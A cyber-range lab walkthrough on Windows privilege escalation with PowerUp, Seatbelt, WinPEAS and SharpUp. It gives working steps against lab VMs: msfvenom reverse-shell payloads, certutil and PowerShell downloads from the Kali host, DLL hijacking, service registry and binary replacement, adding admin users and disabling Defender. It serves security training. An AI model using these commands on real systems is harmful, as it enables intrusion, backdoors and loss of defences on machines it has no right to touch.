## **INTRODUCTION**

**Privilege** **Escalation** refers to the unauthorized or unintended elevation of user or system privileges to gain access to resources or perform actions that would otherwise be restricted. In this scenario, we will be looking at scripts and tools that automate the discovery of Privilege Escalation paths on **Windows** OS.

The scenario will focus on learning the tools for getting information and exploiting privilege escalation.

We will use the following scripts & tools:

- **WinPEAS**
    
- **PowerUp**
    
- **SharpUp**
    
- **Seatbelt**
    

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM.

Browser-based access is provided via the web service for GUI and ssh service for webshell.

|**VM**|**IP**|**Username**|**Password**|
|---|---|---|---|
|Kali|192.168.125.100|rangeadmin|password_CR1|
|Windows|192.168.125.200|ben|password1#|

For VPN access steps see the Rules section.

## **POWERUP**

**PowerUp** is a PowerShell script that helps you to enumerate and exploit privilege escalation against Windows systems. You can download it from the Github page: [**https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc**](https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc)**.**

For this scenario, this script is already provided in the Windows VM in the **Tools** folder on the Desktop.

Launch RDP on the Windows VM and switch to the Tools folder in a Powershell session.

```
cd "C:\Users\ben\Desktop\tools\PowerUp Tool"
```

Once you are in the PowerUp folder let's import the script into the current session using the below command:

```
. .\PowerUp.ps1
```

### **PowerUp Commands**

Below is a list of various enumeration and abuse commands supported by PowerUp script.

|PowerUp Script|Description|
|---|---|
|Get-ServiceUnquoted|Returns services with unquoted paths that also have a space in the name|
|Get-ServiceDetail|Returns detailed information about a specified service|
|Invoke-ServiceAbuse|Modifies a vulnerable service to create a local admin or execute a custom command|
|Write-ServiceBinary|Writes out a patched C# service binary that adds a local admin or executes commands|
|Find-ProcessDLLHijack|Finds potential DLL hijacking opportunities for currently running processes|
|Get-RegistryAlwaysInstallElevated|Checks if the AlwaysInstallElevated registry key is set|
|Get-RegistryAutoLogon|Checks for Autologon credentials in the registry|
|Get-ModifiableRegistryAutoRun|Checks for any modifiable binaries/scripts (or their configs) in HKLM autoruns|
|Invoke-ServiceAbuse -Name 'VulnService' -User hacker -Password Password1337|Adding new user using the given username and password on the command|
|Invoke-ServiceAbuse -Name 'VulnService' -Command "Set-MpPreference -DisableRealtimeMonitoring $true"|Disabling windows defender|

In addition to the above commands, there's also one command that performs all checks as below:

```
Invoke-AllChecks
```

This command will execute all checks supported and provide recommended abuse. For this specific section, we will focus on Abusing Insecure Service Permissions.

Notice the daclsvc service name. This service can be modified with the **AbuseFunction** reference as in the image below.

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/1da5bc5c_daclsvc.png)

In the above output we can understand some of these parameters:

**StartName**: LocalSystem -> LocalSystem means it runs with admin privileges

**CanRestart**: True -> When the restart is **true** means we can restart the service

**AbuseFunction**: The command in this row will let **PowerUp** exploit the service automatically and add a user named **John** with a password of **Password123!** to the administrator’s group.

Let's do it but before let's check the users just to be sure.

```
net users
```

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/d350849b_netusers.png)

Now run the AbuseFunction command:

```
Invoke-ServiceAbuse -Name 'daclsvc'
```

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/d03f0955_useradded.png)

Run `net users` again to verify that the user john has been added and that we have successfully exploited privilege escalation using PowerUp.

We have taken advantage of the weakness named **Insecure Service Permissions.**

> Note: Some tools & scripts are just for gathering information that can help you to do privilege escalation, and do not give commands like PowerUp to suggest exploiting directly like we did.

## **SEATBELT**

Seatbelt is a tool programmed in C# that checks both offensive and defensive security perspectives. The GitHub page of this tool: [**https://github.com/GhostPack/Seatbelt**](https://github.com/GhostPack/Seatbelt) . It is only provided as a C# project on the GitHub page, therefore, you need to compile it manually to use it.

The binary is already provided to you in the following folder: **C:\Users\ben\Desktop\tools\Seatbelt Tool.**

### **Seatbelt Commands**

|Seatbelt Commands|Description|
|---|---|
|.\Seatbelt.exe -group=all|Runs all checks on the system|
|.\Seatbelt.exe OSInfo|Basic OS info (architecture, OS version, etc.)|
|.\Seatbelt.exe TokenPrivileges|Gives current enabled token privileges|
|.\Seatbelt.exe AuditPolicyRegistry|Audit settings via the registry|
|.\Seatbelt.exe EnvironmentVariables|Current system environment variables|
|.\Seatbelt.exe WindowsDefender|Gives the settings of windows defender|
|.\Seatbelt InterestingProcesses|Gives interesting processes, defensive products and admin tools|
|.\Seatbelt WindowsAutoLogon|Gives registry autologon information|
|.\Seatbelt ARPTable|Lists the current ARP table and adapter information|
|.\Seatbelt.exe RDPSavedConnections|Saved RDP connections via registry|

Run the tool with the command below:

```
.\Seatbelt.exe -group=all -full -outputfile="C:\Users\ben\Desktop\seatbeltResults.txt"
```

The flag **-group=all** and **-full** means it will run all commands to enumerate everything. The flag **-outputfile** indicates the location where the output will be saved.

So go and open the txt file saved on the desktop. The output is a lot, therefore we will focus on the services section where we have the service the following service: **dllsvc.**

> If you cant find it just type **CTRL + F** to search for the service.

This service is interesting as it is vulnerable to DLL hijacking.

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/72a48ea2_dllsvc.png)

Start the service by running the below command:

```
net start dllsvc
```

Usually, discovering a DLL Hijack requires analysis of presently installed services and their binaries.

In this section, we will be looking at using Procmon to identify how we can exploit this in a service. I have already mentioned that the dllsvc is our service of interest, in a normal situation you may need to look at multiple services before identifying the vulnerability.

Launch **Process Monitor - Procmon64** as administrator and search for the **dllhijackservice.exe** file.

> Note: Provide **password_CR1** as the password.

First, open it and go to **Filter-> Filter...** and do like the image below.

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/e9f63ea7_proccesmonitor.png)

Same as I'm doing the process name, do the other filters with the **result** and **path**, if you cannot find it stop and start the service again. In the end, after you add 3 filters click **apply** and **ok**.

This will filter the process monitor and will give the below results.

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/1fb99805_dllfound.png)

We can see that the missing DLL file is **hijackme.dll**. The service looks in the path **'C:\Temp'** which is writeable if we go into cmd and see it with icacls command.

```
icacls Temp
```

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/e310d370_temp.png)

The dllsvc service can be vulnerable to dll hijacking so we can start trying by creating our backdoor dll file.

Before we go below we can stop the service with:

```
net stop dllsvc
```

For this to do open Kali Linux from the servers tab and a terminal to do commands.

On the terminal do the command below to create a malicious dll:

```
 msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.125.100 LPORT=4443 -f dll > backdoor.dll
```

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/06b2ef66_dllcreateandhost.png)

After creating just host on the python server:

```
 python -m http.server
```

Open another terminal tab and do:

```
msfconsole
use exploit/multi/handler
set LHOST 192.168.125.100
set LPORT 4443
set payload windows/x64/meterpreter/reverse_tcp
run
```

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/50e4bb12_msfconsole.png)

Ok, the multi/handler is waiting for the connection. Now let's go and transfer the backdoor.dll to our Windows machine.

Do it with this command in Windows Powershell:

```
certutil -urlcache -split -f  "http://192.168.125.100:8000/backdoor.dll" C:\temp\hijackme.dll
```

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/b86a24c4_transferandstartservice.png)

> Note: If we don't use the same name (hijackme.dll) we found in the process monitor the dll hijacking exploit will fail and we will not get admin privilege. So be sure to output the backdoor in Temp folder as hijackme.dll .

Start the service now:

```
net start dllsvc
```

Now we go back to the Kali machine and see for any connection on msfconsole multi handler.

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/cea4fdfb_gotroot.png)

There we see a connection back from the Windows machine and just to verify you have admin privilege do the command below:

```
getuid
```

We have used **DLL Hijacking** to take advantage of the weakness.

Now exit from the connection and let's go to another tool below.

## **WinPEAS - Weak Registry Permissions**

WinPEAS script is an enumeration tool that searches for possible paths to escalate privileges on Windows hosts.

The GitHub page of the tool: **https://github.com/carlospolop/PEASS-ng/tree/master/winPEAS**

It should be compiled to run, so I have done that already. Just go to the location of the winPEAS binary with PowerShell: **C:\Users\ben\Desktop\Tools\winPEASx64 Tool**

## **WinPEAS Commands**

|WinPeas Commands|Description|
|---|---|
|.\winPEASx64.exe|Runs WinPEAS with all checks.|
|.\winPEASx64.exe log=output.txt|Outputs the results in the txt file.|
|.\winPEASx64.exe eventsinfo|Display interesting events information|
|.\winPEASx64.exe processinfo|Checks for process information|
|.\winPEASx64.exe quiet|Runs WinPEAS without displaying banner|
|.\winPEASx64.exe systeminfo|Displays detailed system information.|
|.\winPEASx64.exe userinfo|Runs a check for user information|
|.\winPEASx64.exe networkinfo|Checks for network information|
|.\winPEASx64.exe notcolor|Disables colored output in the console.|
|.\winPEASx64.exe windowscreds|Checks for windows credentials|
|.\winPEASx64.exe applicationsinfo|Checks for installed applications information|

**Before running the tool, to output with color we can use the command below:**

```
REG ADD HKCU\Console /v VirtualTerminalLevel /t REG_DWORD /d 1
```

Run the tool:

```
.\winPEASx64.exe
```

If doesn't output with color, just open another PowerShell and run again. This command runs the basic operation and it runs for every information on the system.

Let's try to see only the service info.

```
.\winPEASx64.exe quiet servicesinfo
```

Notice below as in the image is a regsvc registry which is in full control of us as a user.

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/b3585845_regsvc.png)

What we can do is create a backdoor exe file in Kali and then we can put the backdoor in the temp folder since we know we have also permission there to run.

On Kali do:

```
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.125.100 LPORT=4443 -f exe > backdoor.exe
```

```
 python -m http.server
```

Open another terminal or in the session that you exited from dll hijacking just change the payload:

```
 set payload windows/shell_reverse_tcp
```

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/5473bcb8_multihadnler.png)

On Windows go to the Temp directory with Powershell.

```
cd C:\Temp
powershell wget http://192.168.125.100:8000/backdoor.exe -o backdoor.exe
reg add "HKLM\system\currentcontrolset\services\regsvc" /t REG_EXPAND_SZ /v ImagePath /d "C:\Temp\backdoor.exe" /f
net start regsvc
```

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/61b5c4dc_transferandstart2.png)

So what we have done? We used the backdoor exe located in the Temp directory to run as image-path inside the regsvc registry and then restarting the service, in order to run the backdoor.

Go back to the Kali multi-handler listener and check for the connection coming back.

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/b79e2944_gotntauth.png)

We type the **whoami** command to verify we are **NT Authority** in the system. And yes we are. We used **Weak Registry Permissions** weakness to take advantage.

Exit from the session and let's go to the last tool for this scenario.

## **SharpUp - Insecure Service Executables**

**SharpUp** is like PowerUp script but the difference is that it only gives the most common checks; so no weaponization functions have been implemented to run exploitation.

The GitHub page of the tool: **https://github.com/GhostPack/SharpUp**

I have already compiled the project which is in C#. Go to the location of the tool with PowerShell: **C:\Users\ben\Desktop\Tools\SharpUp Tool**

## **SharpUp Commands**

|SharpUp Commands|Description|
|---|---|
|.\SharpUp.exe audit|Executes all available checks to identify potential privilege escalation vectors.|
|.\SharpUp.exe AlwaysInstallElevated|Checks for the function AlwaysInstallElevated which allows a regular user to install MSI files with high privileges.|
|.\SharpUp.exe ProcessDLLHijack|Searches for process dll hijack paths|
|.\SharpUp.exe ModifiableServiceBinaries|Checks for modified service binaries|
|.\SharpUp.exe HijackablePaths|Check only if there are modifiable paths in the user's %PATH% variable.|
|.\SharpUp.exe check ModifiableScheduledTask|Checks for modifiable Scheduled Tasks|
|.\SharpUp.exe check ModifiableServiceRegistryKeys|Checks for modifiable service in registry keys|
|.\SharpUp.exe check UnquotedServicePath|Checks for unquoted service paths|

So to run the tool:

```
 .\SharpUp.exe audit
```

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/ed4cc0db_sharpuptool.png)

Notice in the section **'Modifiable Service Binaries'** we have a service named filepermsvc which the binary can be modified as SharpUp says.

What do we do? Since we have already done a backdoor.exe we don't need to create another one. You can create if you want.

We just transfer the same backdoor to the desktop directory.

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/235a2129_transferbackdoor.png)

With this command, we copy the backdoor and replace it in the service directory.

```
copy C:\Users\ben\Desktop\backdoor1.exe "C:\Program Files\File Permissions Service\filepermservice.exe"
```

```
 net start filepermsvc
```

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/77039f51_copyandstartservice.png)

Go back to Kali multi-handler in msfconsole:

![](https://cdn.cyberranges.com/public/user/6452363dc43470001d6790a2/ba6ca4f9_gotnt2.png)

Good, we got **NT Authority** using **Insecure Service Executables**.

## **CONCLUSION**

We have successfully learned how to use scripts & tools like WinPEAS, Seatbelt, PowerUp and SharUp to gain privilege escalation.

Go ahead and answer the questions provided in the Assessment.